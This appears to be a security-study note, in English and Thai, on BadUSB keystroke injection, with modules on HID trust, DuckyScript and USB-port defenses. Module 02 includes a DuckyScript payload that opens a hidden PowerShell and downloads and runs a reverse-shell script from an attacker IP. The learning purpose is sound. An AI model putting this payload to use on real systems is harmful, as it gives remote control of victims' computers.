[← Dashboard](../../dashboard/index.md) | [📂 Phase Folder](../) | [📘 Style Guide](../../templates/DOCS-STYLE-GUIDE.md)

# ⚡ Hardware Hacking & BadUSB Keystroke Injection

> **Phase:** [Phase B — Scripting & Recon](../) | **Tags:** `#hardware` `#badusb` `#physical-security` `#duckyscript`  
> **Status:** ⏳ Upcoming | **Focus:** Keystroke Injection, Hak5 Hardware & Hot-plug Defense

> [!NOTE]
> **Standard:** โน้ตนี้ยังอยู่ในเกณฑ์ไฟล์เดียว (`<= ~350 บรรทัด`) — เมื่อเนื้อหาโตเกิน `350 บรรทัด` ให้แยกเป็น Hub-and-Spoke (`<topic>/01-...md`) ตาม [`DOCS-STYLE-GUIDE.md`](../../templates/DOCS-STYLE-GUIDE.md)

---

## 📑 Core Modules Overview

- [ ] [Module 01: Physical Security & HID Trust Model](#module-01-physical-security--hid-trust-model)
- [ ] [Module 02: DuckyScript Payloads & Execution](#module-02-duckyscript-payloads--execution)
- [ ] [Module 03: Hot-plug Attack Mitigations](#module-03-hardware-attack-mitigations)

---

## Module 01: Physical Security & HID Trust Model
- **Status:** ⏳ Not Started
- **Core Concept:** คอมพิวเตอร์ทุกเครื่องถูกออกแบบมาให้เชื่อใจ 'คีย์บอร์ด' (Human Interface Device - HID) 100% โดยไม่มีการตรวจสอบสิทธิ์ BadUSB คือฮาร์ดแวร์ที่ปลอมตัวเป็นคีย์บอร์ดแล้วพิมพ์คำสั่งโจมตีด้วยความเร็ว 1,000 คำต่อนาที

---

## Module 02: DuckyScript Payloads & Execution
- **Status:** ⏳ Not Started
- **Core Concept:** ไวยากรณ์ DuckyScript ในการสั่งเปิด Command Prompt/PowerShell ดาวน์โหลด Payload และปิดหน้าต่างพรางตัว

### 💻 Sample DuckyScript Payload
```text
REM [Target: Windows 10/11 - Open PowerShell & Execute In-Memory Reverse Shell]
DELAY 1000
GUI r
DELAY 500
STRING powershell -WindowStyle Hidden -Exec Bypass -NoProfile -Command "IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.5/payload.ps1')"
ENTER
```

---

## Module 03: Hardware Attack Mitigations
- **Status:** ⏳ Not Started
- **Core Concept:** การป้องกันทางกายภาพ: การล็อกหน้าจอเมื่อไม่อยู่ (`Win + L`), การปิดพอร์ต USB ที่ไม่จำเป็นผ่าน Group Policy (GPO), และการใช้ซอฟต์แวร์ USBGuard บน Linux

### 🧠 Feynman Takeaway & Reflection
#### 💡 แก่นความคิดและกลไกสำคัญ (Core Mental Models)

#### ⚠️ กับดักทางเทคนิคและข้อควรระวัง (Gotchas & Pitfalls)
